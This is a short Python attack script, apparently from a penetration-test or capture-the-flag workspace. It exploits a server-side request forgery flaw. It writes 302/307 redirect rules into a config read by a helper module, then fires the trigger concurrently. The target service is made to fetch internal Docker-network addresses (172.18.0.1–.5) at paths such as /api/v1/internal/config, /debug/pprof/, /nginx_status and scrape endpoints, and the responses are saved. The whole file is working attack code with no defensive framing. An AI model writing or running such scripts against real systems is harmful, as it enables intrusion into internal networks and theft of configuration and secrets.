import sys,json,time,threading,html,re,urllib.parse,urllib.request,urllib.error,ssl,random,os
sys.path.insert(0,'/root/i85414')
import ssrf_eu as S
def merge2(mapping):  # key -> (status,url)
    for _ in range(10):
        try:
            cfg=S.load(); codes=cfg.setdefault("codes",{})
            for k,(st,u) in mapping.items(): codes[S.PREFIX+k]={"status":st,"location":u}
            tmp=S.CFG+".tmp_%d"%random.randint(0,1<<30); json.dump(cfg,open(tmp,"w")); os.replace(tmp,S.CFG); return True
        except Exception: time.sleep(0.2)
    return False
def run2(mapping,concur=4):
    merge2(mapping); time.sleep(0.6); out={}
    def one(k):
        r=S.trigger(k); st,u=mapping[k]; out[k]=r
        v=(r.get("error") or r.get("raw") or r.get("err"))
        print("[%s] st=%s %s dt=%s -> %s"%(k,st,u,r.get("dt"),str(v)[:200]),flush=True)
    ts=[]
    for k in mapping:
        th=threading.Thread(target=one,args=(k,)); th.start(); ts.append(th); time.sleep(0.08)
        while sum(1 for x in ts if x.is_alive())>=concur: time.sleep(0.1)
    for th in ts: th.join()
    return out
stage=sys.argv[1]
if stage=="fetch":
    # GET probes on .3 (waf/gw), .1 (host)
    t={}; i=0
    for ip in ["172.18.0.3","172.18.0.1","172.18.0.4"]:
        for p in ["/api/v1/internal/config","/api/v1/internal/ping","/api/v1/system/info","/nginx_status","/debug/pprof/","/debug/vars","/api/v1/configs/client"]:
            i+=1; t["f%03d"%i]=(302,"http://%s%s"%(ip,p))
    out=run2(t,4)
elif stage=="post":
    # 307 POST to .4/.5 scrape candidates
    t={}; i=0
    for ip in ["172.18.0.4","172.18.0.5"]:
        for p in ["/api/v1/ping","/scrape","/api/v1/scrape","/api/v1/fetch","/api/v1/crawl","/linkedin"]:
            i+=1; t["p%03d"%i]=(307,"http://%s%s"%(ip,p))
    out=run2(t,4)
json.dump(out,open("/root/i85414/ssrf_s7_%s.json"%stage,"w"),indent=1); print("SAVED",stage,len(out))
